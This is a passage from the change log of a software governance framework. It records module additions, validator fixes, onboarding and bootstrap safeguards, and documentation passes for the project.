Lane Contract)**, status `proposed`. Decomposes eight sub-components into a
recommended thin wedge (lane schema + lane-vs-diff lint validator + idempotent
worktree runbook + conflict protocol) and deferred items (cross-agent memory-bus
auto-load, interface-first contract-stub, project-specific rules). No promotion
yet; a PRD would follow. Framed as the multi-agent analog of the module
declare-then-enforce contract.

## 2026-06-14 — consumer upgrade runbook + helper script

Consolidated the consumer-side upgrade sequence (previously spread across
`submodule-integration.md`, `release-and-versioning.md`, and
`maintenance-operations.md`) into a single **[Consumer Upgrade Runbook](../../platform/workflow/consumer-upgrade-runbook.md)**,
and added `platform/bootstrap/upgrade.sh` — a guided, safe helper a consuming
repo runs to bump its auto-harness submodule. The script automates the
deterministic, non-destructive steps (fetch tags, show current pin vs. available
versions, check out a target tag, and preview required artifacts via the existing
dry-run install + `validate-required-artifacts`) and **stops** before the
judgment/mutation steps — it never commits the bump, never runs `install.sh
--force`, and never creates artifacts. Tooling that operationalizes already-
documented behavior (no new module, validator, or enforced claim), so it ships
directly. The three source docs now point to the runbook + script.

## 2026-06-14 — geospatial / GIS deep-domain wedge (implementation)

Shipped Phase 2 of the geospatial vertical (PRD-0024): the three wedge modules
(`geospatial-foundation` + `geospatial-exchange` + `geospatial-bim-georeference`),
four `platform/templates/geospatial/` templates, diagram #15, and the 4-way
`geospatial-bim-twin` composition — **catalog-only / predict-clean** (the modules
are not added to `harness.manifest.yaml`, so the harness's own CI does not activate
them). Catalog counts bumped: 43→46 profile modules / 52→55 total / 84→88 templates
/ 14→15 diagrams / 13→14 compositions. The catalog's first cross-family dependency
(`geospatial-bim-georeference → aec-openbim-exchange`) resolved with no validator
change — confirming the design PR's claim that the `dependsOn` mechanism is already
family-agnostic.

## 2026-06-13 — geospatial / GIS deep-domain wedge (design)

Filed the design contract for the fourth deep-domain vertical: a
`domains/geospatial-*` family governing GIS / mapping data and the BIM↔GIS seam.
OPP-0045 ratifies the decomposed family shape; PRD-0024 promotes a thin
three-module wedge (`geospatial-foundation` + `geospatial-exchange` +
`geospatial-bim-georeference`) plus four geospatial templates, a diagram, and the
first 4-way `geospatial-bim-twin` composition. Design-only per operating-principle
§ 9 — the implementing PR builds the scaffolding. Two harvest enrichments: the
catalog's first cross-family dependency
(`geospatial-bim-georeference → aec-openbim-exchange`) and the first temporal axis
on the jurisdiction-profile forcing artifact (a CRS is place- *and* time-bound).
Geospatial sensitivity is composed via the digital-twin and privacy overlays
rather than a built spine.

## 2026-06-11 — agent catalog interoperability pass

Aligned the agent-module discovery surfaces with the modules that already exist on disk.
The README, platform overview, GitBook SUMMARY, reference index, and `harness-onboarding`
skill now list the first-class agent packs for Claude Code, Codex CLI, Copilot CLI, Cursor,
Gemini CLI, generic LLMs, and OpenClaw instead of routing most non-Claude tools through
`agents/generic-llm`. This keeps new consumer manifests from under-declaring their actual
agent surface when a tool-specific pack already exists.

Also extended `validate-list-completeness.sh` so `platform/agents/*/module.yaml` entries
must appear in the SUMMARY agent catalog, matching the existing profile-module guardrail.
Finally, replaced the stale tracked `.claude/skills/harness-governance/SKILL.md` full
mirror with a thin Claude-native adapter that points back to the canonical
`platform/skills/harness-governance/SKILL.md`. This keeps the tool-local discovery
surface useful without letting `.claude/` become an independent governance source.

## 2026-06-10 — sensitive-paths: composition coverage + disable lever (Issue #88)

`validate-sensitive-paths` required every active `sensitivePath` to overlap a companion
`triggerPath`, but eight of 13 shipped compositions failed across seven modules that
declared sensitive paths they never enforced. Resolved by **self-coverage** — each orphan
folded into its own module's companion rule (generalizing PR #114): `digital-twin`
(`^data/`, `^public/scenarios/`), `node-typescript` (`^tsconfig\.`), `testing-standard`
(jest/vitest/pytest/pyproject/setup config), `web3` (`^src/agents/`), `self-hosted-oss`
(`release-intent.md`; `^CHANGELOG` removed as miscategorized), `healthcare-fhir`
(patient/observation/bundle/phi → risk-register), `healthcare-smart-on-fhir`
(launch/token/oauth → risk-register).

Also fixed **Bug B**: `validate-sensitive-paths.sh` now honors
`overrides.disabledValidations: [sensitive-paths]` (the documented consumer escape hatch),
matching the three sibling validators. **Prevention:** CI + an integration test now run the
validator over every `platform/compositions/*.yaml`. No change to the overlap algorithm or
the validator's doctrine.

## 2026-06-10 — privacy-by-design self-covers its sensitivePaths (PR #114)

The `privacy-by-design` module declared `^auth/`, `^src/.*user`, and `tracking` in
`sensitivePaths` (the advisory WARN layer) but not in its own
`companionRules.triggerPaths` (the enforced VALIDATE layer), so
`validate-sensitive-paths` passed only when another active module happened to
cross-cover those paths — a project activating `privacy-by-design` in isolation
failed the validator with exit 1. Added the three patterns to the data-handling
companion rule's `triggerPaths`, making the module self-sufficient and aligning it
with `healthcare-smart-on-fhir` (which already enforces `^auth/`).

The `module.yaml` change fired the PRD-0004 distillation rule, satisfied by a
`docs/knowledge/shared-observations.md` entry naming the ambient-cross-coverage
masking failure mode (a module's declare-layer and enforce-layer must be internally
self-consistent, not made whole by ambient context). Branch brought current with
`main` (post diagram-#14 / 17-validator state) before this fix.

## 2026-06-10 — Digital Twin family diagram (#14) + entrypoint count bump (PRD-0023 FR-007)

Completes the FR-007 deferral recorded in the Phase-2 entry below. Adds architecture
diagram **#14 "Digital Twin Overlay Family"** to `docs/architecture/diagrams.md` —
the overlay, the `twin-profile.md` forcing artifact, the maturity ladder, and the
composition edges to `aec-iso19650-im` + `privacy-by-design` — and propagates the
diagram count **13→14** across every asserted site (`HARNESS.md`, `README.md`,
`docs/_assets/cover-back.svg`) plus the `diagrams.md` intro line and TOC.
`validate-catalog-counts.sh` already normalizes the word-form "fourteen", so no
validator change was needed.

The `HARNESS.md` edit (`thirteen → fourteen Mermaid diagrams`) trips the
governance-entrypoint companion reflex; it is satisfied here by a `docs/operating-principles.md`
§ 3 bullet ("a new counted surface couples its entrypoint count in the same change"),
which also discharges the PRD-0004 distillation rule. This closes the Digital Twin
overlay end-to-end: the catalog now reads **14 diagrams**, and no DT follow-up remains
except any future capability work.

## 2026-06-10 — management/digital-twin overlay implemented (PRD-0023 Phase 2)

PRD-0023 Phase 2 lands the full `management/digital-twin` implementation as a catalog-only
PR: **module** (`platform/profiles/management/digital-twin/module.yaml` + README),
**10 templates** (twin-profile, overview, scenario-manifest-spec, data-provenance,
model-registry, agent-registry, run-log-spec, uncertainty-policy, publication-policy,
security-boundaries), **2 Half-enforced WARN validators**
(`validate-twin-profile.sh`, `validate-scenario-manifest.sh`),
**skill** (`harness-digital-twin`), **sample composition**
(`digital-twin-prototype.yaml` — digital-twin × privacy-by-design × aec-iso19650-im),
**discoverability** (SUMMARY.md, README.md Module System table, harness-onboarding skill,
discovery-to-composition.md, templates/README.md), and **count propagation**
(modules 42→43/51→52, validators 15→17, skills 7→8, templates 74→84).

Catalog-only (not in `harness.manifest.yaml`); the two new validators are module-gated
and no-op on the harness's own CI (predict-clean posture). The dual-spine anchor
(interoperability/digital-thread + Gemini Principles) is now concrete in the templates.
PRD-0004 distillation rule is satisfied by the Phase-2 observation appended to
`docs/knowledge/shared-observations.md`.

**Deferred to a maintainer follow-up:** diagram FR-007 (family diagram) and the
consequent HARNESS.md diagram-count bump — the companion-rule reflex on HARNESS.md
(editing `— thirteen Mermaid diagrams`) requires an ADR or operating-principles update
in the same commit, disproportionate for a count bump. All diagram-count sites stay 13;
HARNESS.md is untouched in this PR.

## 2026-06-10 — OPP-0044 + ADR-0019 + PRD-0023 filed: Digital Twin / Scenario Runtime overlay (design-only)

Phase-1 design contract for a reusable **Digital Twin / Scenario Runtime** governance
capability, landed as a pure-docs PR per § 9 (split design from implementation).
**OPP-0044** ratifies the opportunity (a recurring twin/scenario pattern across municipal,
real-estate, datacenter, civic, and health projects). **ADR-0019** records the placement
decision — a `management/digital-twin` cross-cutting overlay (default-off opt-in), NOT a
subject-matter domain — and stages the latent "epistemic-discipline" taxonomy category
(shared with `eval-gated-testing`) rather than minting it. **PRD-0023** specifies the v1
overlay: a single `twin-profile.md` forcing artifact, a dual-spine standards anchor
(interoperability/digital-thread + the Gemini Principles), a maturity-gated artifact model,
two Half-enforced WARN validators, a skill, a sample composition, and a diagram — with a §10
Claim Classification block. All implementation (module, templates, validators, skill,
composition, diagram, counts) is **deferred to Phase 2** per § 9.

The overlay is the second cross-cutting discipline overlay after `privacy-by-design`,
generalizing the deep-domain primitives beyond industry verticals. The lead composition is
the built-environment planning-twin stack `domains/aec-iso19650-im` × `management/digital-twin`
× `management/privacy-by-design` — institutionally coherent (CDBB authored both the Gemini
Principles and the UK ISO 19650 transition). The PRD-0004 distillation rule (fired by creating
OPP-0044 and ADR-0019) is satisfied by the second-cross-cutting-overlay observation appended to
`docs/knowledge/shared-observations.md` in the same PR. Design evidence:
`docs/superpowers/specs/2026-06-10-digital-twin-scenario-runtime-overlay-design.md`.

## 2026-06-09 — OPP-0043 + PRD-0022 filed: Cybersecurity OSINT / Maltego wedge (design-only)

Phase-1 design contract for the **third deep-domain vertical** (Cybersecurity),
landed as a pure-docs PR per § 9 (split design from implementation). **OPP-0043**
ratifies the decomposed `domains/cybersec-*` family — `cybersec-osint` (recon + CTI,
promoted to a v1 wedge), `cybersec-red` and `cybersec-blue` (deferred), and Purple
(a documented red × blue composition, never a module) — anchored on MITRE ATT&CK +
PTES and on the real operator tool Maltego. **PRD-0022** specifies the OSINT wedge:
the module, a single family-wide `engagement-charter.md` forcing artifact, a
Half-enforced module-gated WARN validator, the dogfooded Maltego tool entry, and the
`management/privacy-by-design` composition (the catalog's second domain × cross-cutting
composition). All implementation — module, templates, validator (chain 15→16), tool
entries, diagram (#14), composition, and catalog-count propagation — is **deferred to
Phase 2** per § 9.

The family name `domains/cybersec-*` is deliberately disambiguated from the two
existing "security" surfaces: `management/security-static-analysis` (SAST) and
`domains/aec-iso19650-5-security` (built-asset sensitivity). The PRD-0004 distillation
rule (fired by creating OPP-0043) is satisfied by the third-built-domain observation
appended to `docs/knowledge/shared-observations.md` in the same PR. Design evidence:
`docs/superpowers/specs/2026-06-05-cybersecurity-osint-maltego-wedge-design.md`.

## 2026-06-07 — QA + documentation pass: diagram-count drift, GitBook TOC sync, drift-class closure

A QA/documentation-improvement pass focused on GitBook and the architecture diagrams.

- **Diagram-count drift fixed.** `docs/architecture/diagrams.md` (13 numbered
  diagrams, incl. #12 Healthcare and #13 AEC), the cover SVG, and
  `validate-catalog-counts.sh` all read **thirteen**, but `HARNESS.md` and
  `README.md` prose still said **"twelve"** (and HARNESS's list omitted AEC).
  Corrected both; this is a *recurring* drift site (a prior `eleven→twelve` lapse
  is in this log).
- **Drift class closed.** Added the two diagram-count prose sites (HARNESS.md,
  README.md) to the `validate-catalog-counts.sh` assertion table (word-form), so
  this specific recurrence cannot pass CI again. Captured the general rule as a new
  bullet in operating-principles § 3 (an unregistered prose count claim will drift)
  — which also satisfies the kernel governance-entrypoint companion rule fired by
  the HARNESS.md edit.
- **GitBook TOC synced.** `SUMMARY.md` enumerates OPPs/PRDs individually but had
  drifted — it was missing OPP-0038/0040/0041/0042 and PRD-0020/0021 (everything
  filed since #102). Added them. Note: `SUMMARY.md` completeness is **not**
  validated (list-completeness keys on `docs/README.md`), so this list is
  hand-maintained and a candidate for a future completeness check or a
  link-to-the-catalog restructure.

Docs/validator-assertion only; no module or rule change.

---

## 2026-06-07 — OPP-0040 follow-up: canonical cross-platform prerequisites page

Closes the deferred follow-up named in OPP-0040's Disposition: a single
first-contact, cross-platform prerequisites page at
`platform/reference/prerequisites.md` (the matrix — Bash 4+, Ruby 3.0+, ripgrep,
Git `core.symlinks=true` — plus per-platform install commands for macOS / Linux /
Windows-WSL and the macOS Bash-3.2 / Ruby-2.6-shadow gotchas). Other docs now link
to it rather than restating the list.

Also fixes the documentation inconsistency OPP-0040 identified: `README.md`'s
Integrating section previously cross-referenced the **ripgrep** prerequisite to
`submodule-integration.md#prerequisites`, a section that did not list ripgrep.
The README now points at the canonical page, and ripgrep is added to the
submodule-integration and `bootstrap/README.md` requirement lists. Surfaced in
`SUMMARY.md` and the README Reference table. Docs-only; no module/validator change.

---

## 2026-06-07 — PRD-0021 shipped: greenfield onboarding conservatism; OPP-0042 accepted

Implementation PR promoting **OPP-0042** to `accepted` via **PRD-0021**
(skill-guidance change; design + implementation together). Audit-trail entry for
the OPP status flip (opportunity-capture companion rule) and the PRD-0004
distillation observation appended in the same change.

`platform/skills/harness-onboarding/SKILL.md` now names **greenfield** as a
distinct mode (no code *and* no governance docs) alongside doc-only and standard
brownfield, and adds the rule that an operator's verbal description is **intent,
not evidence**: greenfield routes to a discovery posture
(`management/discovery-intake` / `new-product-discovery` / `interview-driven-discovery`),
code-dependent modules are recorded as `# intent:` comments rather than asserted,
and `required-artifacts` stays disabled until real code evidence appears. This
closes the over-assertion seen in the 2026-06-05 incident (a one-line "portfolio
site" prompt produced a full enforcement-on `node-typescript` + `web-app`
manifest). Deferred: a first-class `intent:` manifest schema field (v1 uses
comments). No validator added — onboarding is AI-judgment work, so the claim is
Half-enforced via the skill instruction (§10). `install.sh` unchanged
(`brownfield-lite` already ships `required-artifacts` disabled).

With this, the onboarding-friction cluster (OPP-0040/0041/0042) is fully promoted
and shipped.

---

## 2026-06-06 — PRD-0020 shipped: bootstrap hardening (guards + dependency preflight); OPP-0040 + OPP-0041 accepted

Implementation PR promoting **OPP-0040** and **OPP-0041** to `accepted` via
**PRD-0020** (design + implementation in the same PR). Audit-trail entry for the
OPP status flips (opportunity-capture companion rule) and the PRD-0004
distillation observation appended in the same change.

`platform/bootstrap/install.sh` now, before any write:

- **Hard-fails** if a consumer is being bootstrapped **inside the auto-harness
  platform repo** (Guard A) or **nested inside another git repo** (Guard B), with
  narrow escape hatches (`--inside-platform`, `--allow-nested`). Detection is
  local/unambiguous (enclosing root owns kernel doctrine + the
  `development-harness-framework` manifest).
- Runs a **dependency preflight** (Bash 4+, Ruby ≥ 3.0, ripgrep, git) reporting
  all gaps together with per-platform commands; opt-in `--install-deps`
  auto-installs the safe ones (git/ripgrep, never Ruby); `HARNESS_SKIP_DEPCHECK=1`
  bypasses only the preflight (not the guards).

The `harness-onboarding` skill gains the same instantiation-location STOP-gate as
its first step. Ships with the recovery runbook
(`platform/workflow/recover-misplaced-consumer.md`) and bootstrap test coverage
(29 tests, incl. 5 new). Design decision on auto-install: **opt-in**, because
auto-installing system packages is environment-altering (Tier 4) and Ruby cannot
be fixed reliably from a script (system Ruby shadows package-manager Ruby — the
dogfood machine itself ran Ruby 2.6.10 with no `rg`). OPP-0042 (greenfield
over-assertion) remains `proposed`.

---

## 2026-06-05 — OPP-0040 filed: cross-platform install prerequisites

Audit-trail entry satisfying the `opportunity-capture` OPP companion rule for the
filing of **OPP-0040** (index row added to `candidates.md` in the same change).
The candidate proposes that the harness surface and preflight its real install
prerequisites — **Bash 4+, Ruby 3.0+, ripgrep, Git `core.symlinks=true`** — at the
point of first contact, via a consolidated cross-platform matrix (macOS / Linux /
Windows-WSL) and an up-front `install.sh` preflight pass.

Origin: operator-reported friction adopting on macOS — Bash 3.2 and Ruby were hit
*mid-install*, not at first contact — generalized to the likely-unexamined
Windows/Linux cases. Grounded by concrete in-repo findings: prerequisites are
stated in three reference sections but never in the quickstart's first-contact
flow; `install.sh` hard-preflights Bash but surfaces a missing Ruby only as a late
post-validator follow-up and never preflights ripgrep or git-symlinks; and
`README.md` cross-references the ripgrep requirement to
`submodule-integration.md#prerequisites`, a section that does not list ripgrep —
an internal inconsistency, so the gap is a correctness defect as well as an
ergonomics one. Design is **deferred** (status `proposed`); consolidated-doc vs.
preflight-command shape and the Windows (WSL-first?) stance are open questions in
the record.

---

## 2026-06-05 — OPP-0041 + OPP-0042 filed: onboarding guardrails (containment + greenfield conservatism)

Audit-trail entry satisfying the `opportunity-capture` OPP companion rule for the
filing of **OPP-0041** and **OPP-0042** (index rows added to `candidates.md` and
`docs/README.md` in the same change). Both are forward-looking guardrail
candidates; design is **deferred** (status `proposed`).

Origin: a single 2026-06-05 incident. A contextless greenfield consumer
(`unclenate.com`, described only as "a portfolio site for me") was bootstrapped
*inside* the auto-harness platform working tree. The consumer became a plain
subdirectory with no `.git` of its own, its scaffold was committed into
auto-harness's own history (`chore: add auto-harness as submodule` /
`feat: wire auto-harness via submodule`), and `unclenate.com/.harness` was a
gitlink to auto-harness's own HEAD — the platform mounted inside itself. It was
caught only when a routine "commit this" was about to push the personal site's
files up into the platform repo; every validator had passed. The vestige was fully
removed (the two unpushed scaffold commits dropped, `.gitmodules` entry and
`.git/modules/unclenate.com` deleted, dependent branch rebased clean); the user's
site is being developed in its correct separate location.

- **OPP-0041 (containment safety, general):** bootstrap/onboarding must detect and
  refuse instantiating a consumer inside the platform repo (or any unrelated git
  repo). Detection is local and unambiguous. Confidence high. Pairs with the
  up-front preflight in OPP-0040.
- **OPP-0042 (greenfield conservatism, specific):** contextless greenfield should
  route to discovery rather than asserting a full enforced module set from a
  one-line description; the "conservative module selection" rule is brownfield-shaped
  and needs the inverse default for greenfield. Confidence medium.

The two mirror the maintainer's framing — guardrails "for onboarding in general,
and for complete greenfield projects specifically."

---

## 2026-06-02 — OPP-0038 filed: adopter artifact attribution boundary

Audit-trail entry for the observation appended to
`docs/knowledge/shared-observations.md` (*"The adopter-artifact / host-IP
attribution boundary is computable from git first-authorship"*), satisfying the
`knowledge-capture` observation companion rule. The observation is the
de-identified evidence behind **OPP-0038** (filed same PR; index row added to
`candidates.md`), which proposes a harness convention — and possibly a
`validate-attribution` check — for how a brownfield adopter signs governance
artifacts in a host project they don't own, without asserting affiliation,
ownership, or rights over the host's identity, code, or trademarks. Design is
**deferred** (status `proposed`) to be informed by ongoing adoption practice.

Origin: a fork-held consumer's intake artifacts had been stamped `Owner:
@adopter (HostOrg)`, badging the adopter with the original owner's company;
corrected in the consumer repo. The adopter-artifact vs. host-IP split was shown
to be computable from `git log --diff-filter=A` first-authorship.

---

## 2026-06-01 — Consumer-adoption observations (recommend-vs-adopt drift; fork PR base default)

Audit-trail entry for two observations appended to
`docs/knowledge/shared-observations.md`, satisfying the `knowledge-capture`
observation companion rule. Both were distilled from a consumer-side
adoption session (bumping an external fork-held consumer's `.harness`
submodule pin), not from harness-self development:

1. **Recommend-vs-adopt drift (governance-relevant, OPP candidate).** A
   submodule pin bump moves the trusted commit but never the consumer's
   hard-coded validator invocation list, so newly-recommended CI-template
   steps are silently unadopted. Names an unclosed drift class and three
   candidate harness responses (post-bump template diff step, opt-in
   `validate-ci-currency` advisory, upstream "new consumer-CI step"
   release signal). Design-shaped; not yet specced.
2. **Fork PR base default (informational, onboarding note).** `gh pr
   create` defaults the base to a fork's upstream parent, yielding a
   misleading "no commits between" error; fix is explicit
   `--repo`/`--head` qualification. Relevant to any fork-held brownfield
   consumer.

No rule, validator, or module changed — observations only. The
distillation trigger did not fire (no ADR/OPP/module/manifest edit); this
entry exists solely to satisfy the observation audit-trail rule.

---

## 2026-05-27 documentation-audit working folder — committed to tree

Committed the `documentation-audit-2026-05-27/` working folder (five audit
artifacts: execution roadmap, IA-restructure proposal, safety/security sweep,
refresh notes, CLI-execution prompt) that had been sitting untracked in the
working tree. The folder is already `.placeholder-ignore`'d (it discusses the
date-stamp and placeholder-token conventions as audit prose, not as unfilled
tokens), and the ignore-file comment explicitly tracked "committing the folder
itself" as a separate follow-up — this discharges that follow-up. The folder is
cited as a context source by ADR-0016, ADR-0017, OPP-0037, PRD-0015, PRD-0016,
two implementation plans, the adversarial-fixtures README, and this log; those
prose citations now resolve to a tracked path in clean checkouts. Reference
material only — no governance contract, validator, or module changes.

---

## AEC wedge — PRD-0019 implementation (3 modules + 5 templates + composition)

Implements PRD-0019 (Phase 1, OPP-0039 + PRD-0019 design-only). Ships the
three-module AEC wedge (`aec-iso19650-im`, `aec-openbim-exchange`,
`aec-iso19650-5-security`), five `platform/templates/aec/` artifacts, the
`aec-bim-project.yaml` composition, architecture diagram #13 (AEC Domain Family),
and discoverability + catalog-count propagation (modules 39→42 / 48→51, templates
69→74, diagrams 12→13). Catalog-only — auto-harness does not activate the modules in
its own manifest, so the validator suite stays predict-clean. Second deep-domain
vertical; the catalog's first domain × cross-cutting composition
(`aec-iso19650-5-security` composes with `management/privacy-by-design`). The
accompanying `shared-observations.md` entry captures the second-domain-instance
insight (the compound forcing artifact + the documented composition boundary) and
satisfies the PRD-0004 distillation rule fired by the new module manifests; this
change-log entry is the audit trail for that knowledge-destination touch.

---

## AEC wedge — OPP-0039 + PRD-0019 (design-only)

Filed the AEC domain-family opportunity (OPP-0039; decomposed — 3-module wedge
promoted, 3 deferred) and the wedge design contract (PRD-0019, with a §10 Claim
Classification block). Phase 1 of the second deep-domain vertical; design-only per
§ 9. Implementation (3 `domains/aec-*` modules, 5 `templates/aec/` artifacts,
discoverability, a family diagram, and the `aec-bim-project.yaml` composition)
deferred to Phase 2.

---

## Documentation quality + organization pass (catalog consistency + navigation)

An audit-driven pass after the healthcare + privacy-by-design catalog growth (now 39
modules / 15 validators / 69 templates / 12 diagrams). Fixed cross-doc consistency drift
that no validator enforces: stale prose counts (HARNESS.md eleven→twelve diagrams; SUMMARY
eight→fifteen validators), missing module rows (README Module System table + Platform
Structure tree: privacy-by-design, security-static-analysis, eval-gated-testing,
interview-driven, agentic-interfaces, cryptographic-identity), the missing
validate-privacy-by-design validator-table row, and the SUMMARY ADR/PRD index (ADR-0018,
PRD-0017, PRD-0018). Organization: a healthcare deep-domain-family grouping in SUMMARY, a
regulated/deep-domain reader path + management-overlay posture note in how-to-read.md, and
collapsing HARNESS.md's duplicated "Consuming" section to a pointer (sharpening the
self-governance boundary). Housekeeping: excluded the untracked documentation-audit-2026-05-27/
folder from placeholder + markdownlint self-scan (removes the stash-before-validate hazard).
Deferred (tracked in the 2026-05-27 audit roadmap): Wave 3 (visual program) and Wave 6 (IA
migration).

---

## Privacy by Design — Phase 2 implementation (`management/privacy-by-design`)

Implements PRD-0018 / ADR-0018 (Phase 1, merged #97). Adds the default-on
`management/privacy-by-design` overlay, a module-gated WARN-posture
`validate-privacy-by-design.sh`, the `platform/templates/privacy/` family (incl.
the bias-guardrail `privacy-profile.md`), the default-active mechanism
(install.sh generated manifest + discovery Step 6 + bootstrap-quickstart), init-flow
education, and CI wiring. Catalog counts: modules 38→39 / 47→48, templates 66→69,
validators 14→15. The accompanying `shared-observations.md` entry captures the
cross-vertical-primitive-reuse insight (privacy reusing the deep-domain
neutral-core + forcing-artifact + bias-guardrail pattern) and satisfies the
PRD-0004 distillation rule fired by the new module; this change-log entry is the
audit trail for that knowledge-destination touch. Dogfood deferred: auto-harness
does not activate the overlay in its own manifest (validator gated → exit 0).

---

## Healthcare wedge — both domain modules shipped (`healthcare-fhir` + `healthcare-smart-on-fhir`)

Full PRD-0017 healthcare-wedge implementation. Both profile modules landed:

- `platform/profiles/domains/healthcare-fhir/` — jurisdiction-neutral FHIR data-layer overlay;
  required artifacts `fhir-resource-map.md` + `jurisdiction-profile.md` (forcing bias-guardrail);
  two PHI-aware companion rules; `sensitivePaths` covering `fhir/`, `src/FHIR/`, and PHI-adjacent
  path fragments.
- `platform/profiles/domains/healthcare-smart-on-fhir/` — SMART on FHIR app-launch + OAuth scope
  overlay; required artifact `smart-scope-map.md`; trust-role axes (provider-launch / patient-access)
  documented; depends on `healthcare-fhir`.
- Three templates under `platform/templates/healthcare/` scaffolding the required artifacts.
- Sample composition `platform/compositions/healthcare-fhir-app.yaml`.
- Architecture diagram #12 (Healthcare Domain Family) added to `docs/architecture/diagrams.md`.
- Discoverability propagation: SUMMARY.md, README.md module-system table, onboarding skill
  required-artifacts column, and discovery-to-composition Step 6 decision matrix updated.

Catalog counts: 38 profile modules, 47 total in-tree, 66 templates, 12 diagrams.

---

## OPP-0013 status normalized to the documented enum (`accepted`) — Copilot review

Copilot review on PR #90 flagged that OPP-0013's `**Status:** partially-accepted` is not a
member of the documented OPP status enum
(`proposed | exploring | accepted | declined | superseded`). Normalized the status value to
`accepted` (the promotion contract is satisfied — PRD-0017 is referenced) and moved the
"partial promotion" nuance into Disposition prose,
across OPP-0013, `candidates.md`, and this change-log. The validator suite did not catch the
off-enum value because no validator enforces status-enum membership; the lesson is recorded
in `docs/knowledge/shared-observations.md`. Extending the enum to a real `partially-accepted`
state would be a separate ADR-gated decision, deliberately not taken here.

---

## OPP-0013 partial promotion — healthcare FHIR + SMART-on-FHIR wedge

OPP-0013 moves from `proposed` to `accepted` (partial promotion): the FHIR + SMART-on-FHIR
sub-modules are promoted to a v1 wedge via PRD-0017. The other ten sub-modules remain
proposed within this OPP. Rationale and design context: PRD-0017 +
docs/superpowers/specs/2026-06-01-deep-industry-domains-healthcare-wedge-design.md.

---

## Wave 4.2 — Module README standardization (heading / depends-conflicts / See Also)

Closes Refresh #2 M-b from execution-roadmap §7: every module README under
`platform/profiles/**/README.md` (36 files) now carries the same three
structural elements in the same positions — a `# {Family} Overlay: {Name}`
H1, a fixed-position `**Depends on:** … / **Conflicts with:** …` callout
immediately beneath it, and a `## See Also` block at the foot.

**ADR-fragment rationale (the decision, not just the diff):** We standardize
on the `{Family} Overlay: {Name}` H1 pattern and the inline-bold
depends/conflicts callout because **the prior diversity was unintentional
drift, not a designed difference.** 35 of 36 READMEs already used the Overlay
heading; only `testing-standard` diverged (`# testing-standard`), and the
depends/conflicts disclosure existed inline in a handful of modules
(media-pipeline, supabase, prototype, production-saas) while the other 32
disclosed it only in `module.yaml`. Standardizing now — rather than after more
modules accrete — converges the set while it is still small enough to do in one
pass. This does not rise to a full ADR: no governance contract, validator
behavior, or trust-tier semantic changes; it is an editorial-convergence
decision and belongs in the change-log per the roadmap's explicit guidance for
this item.

**Canonical shape chosen:**

- **H1:** `# {Family} Overlay: {Name}` — the existing 35/36 majority pattern.
  Only `testing-standard` was renamed (`# testing-standard` →
  `# Management Overlay: Testing Standard`).
- **Callout:** two consecutive bold lines (`**Depends on:** …` then
  `**Conflicts with:** …`) sourced from each module's `module.yaml`
  `dependsOn` / `conflictsWith`. Inline-bold was already the de-facto winner
  among modules that disclosed dependencies in prose; it carries the smallest
  typographic footprint and reads cleanly for the common
  `kernel/base` / None case.
- **See Also:** a per-module curated block (module.yaml, active-modules table,
  and related modules / skills / templates / ADRs / PRDs as relevant). Modules
  that already had a `## See Also` or `## References` block kept their curated
  content — the heading was normalized to `## See Also` where it read
  `## References`, and `domains/agentic-interfaces` (which had both an
  industry-references list and a See Also block) had its references heading
  renamed to `## Industry References` to preserve the distinct semantics.

**Renderer-safety note:** template-directory references in newly authored
See Also blocks are written as backtick inline code
(`` `platform/templates/<x>/` ``) rather than markdown links, because
`validate-doc-references.sh` (renderer-aware) flags `dir/` link targets — a
bare directory target 404s in GitBook. This matches the convention the
pre-existing See Also blocks already used.

**Verification:** all 14 validators green; markdownlint clean; every deletion
in the diff is an intentional heading rename or a de-duplicated inline
depends/conflicts sentence (the inline disclosures in media-pipeline, supabase,
prototype, production-saas, agentic-interfaces, agentic-ui, project-standard
were reflowed into prose so the canonical callout is the single source).

---

## Wave 4.5 (partial) — Governance-doc banners on adr / requirements (opportunities deferred)

Closes Refresh #1 L-a from execution-roadmap §7 *partially*: the two governance-record
directories that previously had no `README.md` (`docs/adr/`, `docs/requirements/`) now
carry "contributor / maintainer surface" banners at the top of newly created
README files. The third directory (`docs/opportunities/`) is deferred — its
banner addition surfaced a companion-rule design tension that is the
maintainer's call to resolve, not an implementation-time fix.

**What shipped:**

- `docs/adr/README.md` — created (the directory previously had no README).
  Body explains what ADRs are (durable structural-decision records), the
  authoring contract (template path, sequential numbering, list-completeness
  catalog entry), and the three-state status flow
  (Proposed → Accepted → Superseded — no Declined; declined drafts are
  unwound).
- `docs/requirements/README.md` — created (the directory previously had no
  README). Body explains what PRDs are (design contracts bridging OPP →
  implementation), names the operating-principles §9 (design-first) and §10
  (claim-classification) conventions in force for new PRDs, and the
  four-state status flow (Proposed → Accepted → Implemented → Superseded).

**Banner pattern:** Matches the existing `> **New here?**` convention
already used in `HARNESS.md` and `docs/README.md` — parallel voice and
link-target so the two newly bannered directories present a consistent "you
may be in the wrong place" signal. Creating standalone `README.md` files
(rather than only banner snippets in the catalog) means GitHub's directory
view at `docs/adr/` and `docs/requirements/` now renders the orientation
directly when a user navigates into either folder.

**Why `docs/opportunities/` was deferred:** The
`management/opportunity-capture` companion-rule
(`platform/profiles/management/opportunity-capture/module.yaml`) treats *any*
edit to `docs/opportunities/README.md` as a structural change to the
opportunity-capture *policy* and requires a paired ADR. A visitor-orientation
banner is neither a structural change (no record-structure / Write Policy /
status-semantics edit) nor a candidates.md-eligible reorganization
(no cluster heading or OPP-NNNN line item change). The rule's human-review
text already acknowledges this case ("If the diff is purely organizational,
the change belongs in candidates.md") but the regex layer fires on any
README.md touch. This is an over-broad rule firing against a governance-neutral
edit, and the carve-out (e.g., a regex that explicitly permits banner / visitor-
orientation prefatory blocks, or an explicit ADR documenting the carve-out
shape) is a design decision the maintainer needs to author rather than an
implementation patch.

The OPP-side banner closure will land in a follow-up once either an ADR
carves out banner additions, the companion-rule regex tightens to fire only
on substantive-section changes, or both.

**Out of scope:** No catalog updates needed — list-completeness does not
enforce SUMMARY.md rows for governance-directory READMEs (only for module
rows; deferred to Wave 6 per ADR-0016). No new module.yaml changes in this
PR; the companion-rule design discussion is captured here but not enacted.

Wave 4 status after this PR: 4.5 *partially closed*; full closure pending the
OPP-side follow-up. PR count: 4 of 11 fully closed (4.3 / 4.4 / 4.8 / 4.10),
with 4.5 partial covering two of three READMEs.

---

## Wave 4 Content Polish — Batch 1 (4.4 + 4.8 + 4.10)

Three independent content-polish items from execution-roadmap §7 shipped as a
single bundled PR. First active-mode work item after Wave 5 sprint closure.

**What shipped:**

- **4.4 (Refresh #2 M-i)** — `platform/workflow/bootstrap-quickstart.md`
